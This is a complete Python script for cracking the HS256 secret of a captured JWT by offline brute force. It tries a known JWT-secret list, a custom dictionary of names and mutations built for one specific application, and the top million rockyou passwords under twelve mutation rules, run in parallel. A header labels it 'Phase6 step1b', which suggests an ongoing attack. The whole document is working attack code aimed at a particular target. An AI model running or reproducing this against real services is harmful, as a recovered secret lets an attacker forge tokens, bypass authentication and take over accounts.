# -*- coding: utf-8 -*-
"""Phase6 step1b: offline HS256 JWT secret crack, round 2.
Sources: (A) wallarm jwt.secrets.list + app-specific dictionary with mangles;
         (B) rockyou top 1M lines x 12 mutation rules.
"""
import base64, hashlib, hmac, json, os, sys, time, multiprocessing as mp

JWT_FILE = "jwt_sample.txt"
OUT = "jwt_crack2_result.json"
SECRETS_LIST = "wordlists/jwt.secrets.list"
ROCKYOU = "wordlists/rockyou.txt"
ROCKYOU_LINES = 1_000_000

tok = open(JWT_FILE, encoding="utf-8").read().strip()
h, p, s = tok.split(".")
SIGN_IN = (h + "." + p).encode("ascii")
TARGET = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

APP_WORDS = ["yuji", "yujiweb", "yujikefu", "yujikf", "yjkft", "yjkftzczczc", "bbroot", "kf", "kftzc",
             "kefu", "yushao", "yumem", "xnvnnufu", "txzxkf", "yuji2026", "yuji888", "secret", "jwt",
             "jwtsecret", "jwt_secret", "jwt-secret", "yuji-secret", "yujisecret", "nodejs", "express",
             "kft", "yjkf", "yjkefu", "yj", "summer", "yujiadmin", "yujikf2026", "yujikefu2026",
             "your-256-bit-secret", "your-secret-key", "changeme", "supersecret", "mysecret",
             "yuji-secret-key", "yuji_jwt_secret", "yuji2025", "yuji2024", "kefu2026", "rainseason"]
SUFFIXES = ["", "123", "1234", "123456", "12345678", "888", "666", "2023", "2024", "2025", "2026",
            "!", "@", "@123", "@2026", "#", "520", "1314", "000", "1", "01", "abc", "ABC", "!@#"]
PREFIXES = ["", "@", "admin", "kf", "yuji", "yj"]

def app_candidates():
    seen = set()
    for w in APP_WORDS:
        variants = {w, w.upper(), w.capitalize(), w.title()}
        for v in list(variants):
            for suf in SUFFIXES:
                for pre in PREFIXES[:1] if not suf else [""]:
                    c = pre + v + suf
                    if c not in seen:
                        seen.add(c); yield c
    for w in APP_WORDS:
        for pre in PREFIXES[1:]:
            for suf in ["", "123", "@2026"]:
                c = pre + w + suf
                if c not in seen:
                    seen.add(c); yield c

def check(c):
    b = c.encode("utf-8", "ignore") if isinstance(c, str) else c
    return hmac.digest(b, SIGN_IN, "sha256") == TARGET

def rockyou_bounds(nproc):
    # find byte offset after ROCKYOU_LINES lines
    with open(ROCKYOU, "rb") as f:
        for _ in range(ROCKYOU_LINES):
            if not f.readline():
                break
        limit = f.tell()
    bounds = []
    for i in range(nproc + 1):
        off = limit * i // nproc
        if i == 0:
            bounds.append(0)
        elif i == nproc:
            bounds.append(limit)
        else:
            with open(ROCKYOU, "rb") as f:
                f.seek(off); f.readline(); bounds.append(f.tell())
    return bounds

RULES = ["same", "cap", "up", "d123", "d1234", "d123456", "d888", "d2024", "d2025", "d2026", "d1", "bang"]

def mut(w, rule):
    if rule == "same": return w
    if rule == "cap": return w.capitalize()
    if rule == "up": return w.upper()
    if rule == "d123": return w + b"123"
    if rule == "d1234": return w + b"1234"
    if rule == "d123456": return w + b"123456"
    if rule == "d888": return w + b"888"
    if rule == "d2024": return w + b"2024"
    if rule == "d2025": return w + b"2025"
    if rule == "d2026": return w + b"2026"
    if rule == "d1": return w + b"1"
    if rule == "bang": return w + b"!"
    return w

def worker(args):
    start, end, idx = args
    f = open(ROCKYOU, "rb")
    if start:
        f.seek(start - 1); f.readline()
    pos = f.tell(); count = 0; found = None
    digest = hmac.digest
    while pos < end:
        line = f.readline()
        if not line: break
        pos = f.tell()
        w = line.rstrip(b"\r\n")
        if not w: continue
        for r in RULES:
            count += 1
            if digest(mut(w, r), SIGN_IN, "sha256") == TARGET:
                found = mut(w, r); break
        if found: break
    f.close()
    return idx, count, found

def save(res):
    json.dump(res, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=2)

def main():
    t0 = time.time(); total = 0
    # A1: wallarm list
    if os.path.exists(SECRETS_LIST):
        for line in open(SECRETS_LIST, "rb"):
            w = line.rstrip(b"\r\n")
            if not w: continue
            total += 1
            if hmac.digest(w, SIGN_IN, "sha256") == TARGET:
                res = {"found": True, "secret": w.decode("utf-8", "replace"), "source": "jwt.secrets.list",
                       "candidates": total, "elapsed_sec": round(time.time() - t0, 2)}
                save(res); print(json.dumps(res, ensure_ascii=False)); return
    # A2: app dict
    for c in app_candidates():
        total += 1
        if check(c):
            res = {"found": True, "secret": c, "source": "app_dict", "candidates": total,
                   "elapsed_sec": round(time.time() - t0, 2)}
            save(res); print(json.dumps(res, ensure_ascii=False)); return
    a_elapsed = round(time.time() - t0, 2)
    print("phase A done:", total, "candidates", a_elapsed, "s", flush=True)

    # B: rockyou mutations
    nproc = min(20, os.cpu_count() or 4)
    bounds = rockyou_bounds(nproc)
    jobs = [(bounds[i], bounds[i + 1], i) for i in range(nproc)]
    b_total = 0
    with mp.Pool(nproc) as pool:
        for idx, count, found in pool.imap_unordered(worker, jobs):
            b_total += count
            print("chunk %d: %d cands, elapsed %.1fs" % (idx, count, time.time() - t0), flush=True)
            if found is not None:
                res = {"found": True, "secret": found.decode("utf-8", "replace"), "source": "rockyou_rules",
                       "candidates": total + b_total, "elapsed_sec": round(time.time() - t0, 2)}
                save(res); print("FOUND:", res, flush=True); pool.terminate(); return
    res = {"found": False, "phase_a_candidates": total, "phase_b_candidates": b_total,
           "total_candidates": total + b_total, "elapsed_sec": round(time.time() - t0, 2),
           "rate_per_sec": int((total + b_total) / (time.time() - t0)),
           "sources": ["wordlists/jwt.secrets.list (103979)", "app_dict", "rockyou top 1M x 12 rules"]}
    save(res); print(json.dumps(res, ensure_ascii=False), flush=True)

if __name__ == "__main__":
    main()
